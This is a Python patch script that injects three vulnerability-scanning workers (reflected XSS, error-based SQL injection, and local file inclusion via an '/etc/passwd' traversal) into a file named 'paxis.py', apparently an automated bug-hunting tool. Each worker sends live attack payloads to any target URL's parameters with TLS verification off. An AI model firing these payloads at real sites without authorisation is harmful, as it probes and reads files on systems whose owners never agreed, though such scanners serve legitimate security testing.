import re

with open("paxis.py", "r", encoding="utf-8") as f:
    content = f.read()

prompt_old = r'"     - tech_detect \(target: url\)\\n"\n\s*"     - waf_detect \(target: url\)\\n"'
prompt_new = r'''"     - tech_detect (target: url)\n"
"     - waf_detect (target: url)\n"
"     - xss_hunter (target: url_with_params)\n"
"     - sqli_hunter (target: url_with_params)\n"
"     - lfi_hunter (target: url_with_params)\n"'''

content = re.sub(prompt_old, lambda _: prompt_new, content, count=1)

worker_old = r'elif worker_type == "js_mapper":'

worker_new = r'''elif worker_type == "xss_hunter":
                            target_url = target if target.startswith('http') else 'http://' + target
                            try:
                                import urllib.parse
                                parsed = urllib.parse.urlsplit(target_url)
                                params = urllib.parse.parse_qsl(parsed.query)
                                if not params:
                                    output_text = f"XSS Hunter: No parameters found in {target_url} to test."
                                else:
                                    payload = "\"><script>alert('paxis_xss')</script>"
                                    vuln_found = False
                                    for i in range(len(params)):
                                        test_params = params.copy()
                                        test_params[i] = (test_params[i][0], payload)
                                        test_query = urllib.parse.urlencode(test_params)
                                        test_url = urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path, test_query, parsed.fragment))
                                        r = requests.get(test_url, timeout=10, verify=False)
                                        if payload in r.text:
                                            output_text = f"🚨 [BUG FOUND] Reflected XSS vulnerability! Payload executed unescaped on parameter '{params[i][0]}'.\nProof of Concept: {test_url}"
                                            vuln_found = True
                                            break
                                    if not vuln_found:
                                        output_text = f"XSS Hunter completed: No reflected XSS found on {target_url}."
                            except Exception as e:
                                output_text = f"XSS Hunter failed: {e}"

                        elif worker_type == "sqli_hunter":
                            target_url = target if target.startswith('http') else 'http://' + target
                            try:
                                import urllib.parse
                                parsed = urllib.parse.urlsplit(target_url)
                                params = urllib.parse.parse_qsl(parsed.query)
                                if not params:
                                    output_text = f"SQLi Hunter: No parameters found in {target_url} to test."
                                else:
                                    payloads = ["'", "'-", "';--", '"']
                                    db_errors = ["you have an error in your sql syntax", "warning: mysql", "unclosed quotation mark after the character string", "quoted string not properly terminated", "pg_query(): query failed"]
                                    vuln_found = False
                                    for i in range(len(params)):
                                        for payload in payloads:
                                            test_params = params.copy()
                                            test_params[i] = (test_params[i][0], test_params[i][1] + payload)
                                            test_query = urllib.parse.urlencode(test_params)
                                            test_url = urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path, test_query, parsed.fragment))
                                            r = requests.get(test_url, timeout=10, verify=False)
                                            for error in db_errors:
                                                if error in r.text.lower():
                                                    output_text = f"🚨 [BUG FOUND] SQL Injection vulnerability! Database error triggered on parameter '{params[i][0]}' with payload '{payload}'.\nProof of Concept: {test_url}\nError snippet: {error}"
                                                    vuln_found = True
                                                    break
                                            if vuln_found: break
                                        if vuln_found: break
                                    if not vuln_found:
                                        output_text = f"SQLi Hunter completed: No obvious SQL errors found on {target_url}."
                            except Exception as e:
                                output_text = f"SQLi Hunter failed: {e}"

                        elif worker_type == "lfi_hunter":
                            target_url = target if target.startswith('http') else 'http://' + target
                            try:
                                import urllib.parse
                                parsed = urllib.parse.urlsplit(target_url)
                                params = urllib.parse.parse_qsl(parsed.query)
                                if not params:
                                    output_text = f"LFI Hunter: No parameters found in {target_url} to test."
                                else:
                                    payload = "../../../../etc/passwd"
                                    vuln_found = False
                                    for i in range(len(params)):
                                        test_params = params.copy()
                                        test_params[i] = (test_params[i][0], payload)
                                        test_query = urllib.parse.urlencode(test_params)
                                        test_url = urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path, test_query, parsed.fragment))
                                        r = requests.get(test_url, timeout=10, verify=False)
                                        if "root:x:0:0" in r.text:
                                            output_text = f"🚨 [BUG FOUND] Local File Inclusion (LFI) vulnerability! Extracted /etc/passwd via parameter '{params[i][0]}'.\nProof of Concept: {test_url}"
                                            vuln_found = True
                                            break
                                    if not vuln_found:
                                        output_text = f"LFI Hunter completed: No LFI found on {target_url}."
                            except Exception as e:
                                output_text = f"LFI Hunter failed: {e}"
                        
                        elif worker_type == "js_mapper":'''

content = content.replace(worker_old, worker_new)

with open("paxis.py", "w", encoding="utf-8") as f:
    f.write(content)

print("Replacement successful")
